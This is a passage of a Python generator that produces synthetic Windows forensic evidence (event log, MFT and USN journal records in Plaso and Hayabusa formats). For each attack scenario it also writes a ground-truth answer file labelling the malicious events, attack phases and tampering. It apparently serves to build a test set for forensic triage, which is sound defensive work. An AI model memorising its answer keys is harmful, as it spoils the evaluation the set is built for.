    ET.SubElement(system, "TimeCreated", SystemTime=format_windows_time(ev.raw_time))
    ET.SubElement(system, "EventRecordID").text = str(ev.record_id)
    ET.SubElement(system, "Channel").text = ev.channel
    ET.SubElement(system, "Computer").text = fqdn
    data = ET.SubElement(root, "EventData")
    for k, v in ev.data.items():
        ET.SubElement(data, "Data", Name=k).text = v
    return ET.tostring(root, encoding="unicode")


def _message(ev: SynthEvent) -> str:
    parts = "; ".join(f"{k}: {v}" for k, v in list(ev.data.items())[:6])
    return f"[{ev.event_id}] {EVENT_TEXT.get(ev.event_id, 'Event')} {parts}".strip()


def _plaso_record(ev: SynthEvent) -> dict:
    raw = ev.raw_time
    common = {
        "__container_type__": "event",
        "__type__": "AttributeContainer",
        "datetime": raw.isoformat(timespec="microseconds"),
        "timestamp": _epoch_us(raw),
        "hostname": ev.host,
    }
    if ev.kind == "evtx":
        fqdn = f"{ev.host}.{DOMAIN}"
        log = f"C:\\Windows\\System32\\winevt\\Logs\\{EVTX_FILE[ev.channel]}"
        return {**common, "data_type": "windows:evtx:record", "parser": "winevtx",
                "timestamp_desc": "Creation Time", "computer_name": fqdn, "event_identifier": ev.event_id,
                "event_level": 4, "record_number": ev.record_id, "source_name": ev.provider,
                "strings": list(ev.data.values()), "message": _message(ev), "xml_string": _evtx_xml(ev, fqdn),
                "filename": log, "display_name": f"OS:{log}"}
    if ev.kind == "mft":
        attr = MFT_ATTR_SI if ev.attr == "SI" else MFT_ATTR_FN
        return {**common, "data_type": "fs:stat:ntfs", "parser": "mft", "timestamp_desc": "Creation Time",
                "attribute_type": attr, "file_reference": ev.file_ref, "name": ev.path.rsplit("\\", 1)[-1],
                "filename": ev.path, "display_name": f"NTFS:{ev.path}", "is_allocated": True,
                "path_hints": [ev.path],
                "message": f"{ev.path} File reference: {ev.file_ref} Attribute type: {attr}"}
    parent_ref = _file_ref(ev.host, _parent(ev.path))
    reasons = ", ".join(decode_usn_reasons(ev.reason))
    return {**common, "data_type": "fs:ntfs:usn_change", "parser": "usnjrnl",
            "timestamp_desc": "Content Modification Time", "filename": ev.name, "file_reference": ev.file_ref,
            "parent_file_reference": parent_ref, "update_reason_flags": ev.reason,
            "update_sequence_number": ev.usn, "update_source_flags": 0, "file_attribute_flags": 32,
            "message": f"{ev.name} File reference: {ev.file_ref} Parent file reference: {parent_ref} "
                       f"Update reason: {reasons}"}


_CHANNEL_TO_ABBR = {v: k for k, v in HAYABUSA_CHANNEL_ABBR.items()}


def _hayabusa_records(ev: SynthEvent) -> Iterator[dict]:
    inverse = {canon: abbr for abbr, canon in hayabusa_field_map(ev.event_id).items()}
    details: dict[str, str] = {}
    extra: dict[str, str] = {}
    for k, v in ev.data.items():
        (details if k in inverse else extra)[inverse.get(k, k)] = v
    raw = ev.raw_time
    for title, level, tactics in ev.rules:
        yield {
            "Timestamp": f"{raw:%Y-%m-%d %H:%M:%S}.{raw.microsecond // 1000:03d} +00:00",
            "RuleTitle": title,
            "Level": level,
            "Computer": f"{ev.host}.{DOMAIN}",
            "Channel": _CHANNEL_TO_ABBR[ev.channel],
            "EventID": ev.event_id,
            "RecordID": ev.record_id,
            "Details": details,
            "ExtraFieldInfo": extra,
            "MitreTactics": list(tactics),
            "RuleFile": title.lower().replace(" ", "_").replace("*", "").replace("(", "").replace(")", "") + ".yml",
            "EvtxFile": f"C:\\triage\\{ev.host}\\{EVTX_FILE[ev.channel]}",
        }


def _ground_truth(scenario: str, seed: int, events: list[SynthEvent], tamper: list[dict]) -> dict:
    malicious = sorted((e for e in events if e.phase), key=lambda e: e.true_time)
    claims = sorted({(e.host, e.phase) for e in malicious}, key=lambda hp: (hp[0], hp[1].order))
    return {
        "scenario": scenario,
        "description": SCENARIOS[scenario],
        "seed": seed,
        "t0": T0.isoformat(),
        "hosts": HOST_ROLE,
        "events": [{
            "event_key": e.key() if e.present else None,
            "host": e.host,
            "phase": e.phase.value,
            "true_time": e.true_time.isoformat(),
            "recorded_time": e.raw_time.isoformat() if e.present else None,
            "present": e.present,
            "artifact": e.summary(),
        } for e in malicious],
        "claims": [{"claim_id": claim_id_for(h, p), "host": h, "phase": p.value, "label": 1} for h, p in claims],
        "tamper": tamper,
        "counts": {
            "malicious_events": len(malicious),
            "malicious_present": sum(e.present for e in malicious),
            "benign_events": sum(1 for e in events if not e.phase and e.present),
        },
    }


def write_scenario(scenario: str, out_dir: Path | str, seed: int = 42) -> dict[str, Path]:
    """Generate one scenario into ``out_dir`` and return the written paths."""
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    events, tamper = build_scenario(scenario, seed)
    present = sorted((e for e in events if e.present), key=lambda e: (e.raw_time, e.kind, e.host))

    plaso_lines = [json.dumps(_plaso_record(e), ensure_ascii=False) for e in present]
    hay_lines = [json.dumps(r, ensure_ascii=False) for e in present if e.kind == "evtx"
                 for r in _hayabusa_records(e)]
    gt = _ground_truth(scenario, seed, events, tamper)
    gt["counts"].update(plaso_lines=len(plaso_lines), hayabusa_lines=len(hay_lines))

    paths = {"plaso": out / "plaso.jsonl", "hayabusa": out / "hayabusa.jsonl", "ground_truth": out / "ground_truth.json"}
    for key, lines in (("plaso", plaso_lines), ("hayabusa", hay_lines)):
        with open(paths[key], "w", encoding="utf-8", newline="\n") as fh:
            fh.write("\n".join(lines) + "\n")
    with open(paths["ground_truth"], "w", encoding="utf-8", newline="\n") as fh:
        json.dump(gt, fh, indent=2)
        fh.write("\n")
    return paths


def generate_all(out_root: Path | str, seed: int = 42) -> dict[str, dict[str, Path]]:
    return {s: write_scenario(s, Path(out_root) / s, seed) for s in SCENARIOS}


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Generate synthetic Plaso/Hayabusa evidence + ground truth.")
    ap.add_argument("--scenario", default="all", choices=[*SCENARIOS, "all"])
    ap.add_argument("--out", default="data", help="output root directory (default: data)")
    ap.add_argument("--seed", type=int, default=42)
    args = ap.parse_args(argv)
    targets = list(SCENARIOS) if args.scenario == "all" else [args.scenario]
    for s in targets:
        paths = write_scenario(s, Path(args.out) / s, args.seed)
        gt = json.loads(paths["ground_truth"].read_text(encoding="utf-8"))
        c = gt["counts"]
        print(f"{s}: plaso={c['plaso_lines']:3d} hayabusa={c['hayabusa_lines']:3d} "
              f"malicious={c['malicious_present']}/{c['malicious_events']} tamper={len(gt['tamper'])}  -> {paths['plaso'].parent}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
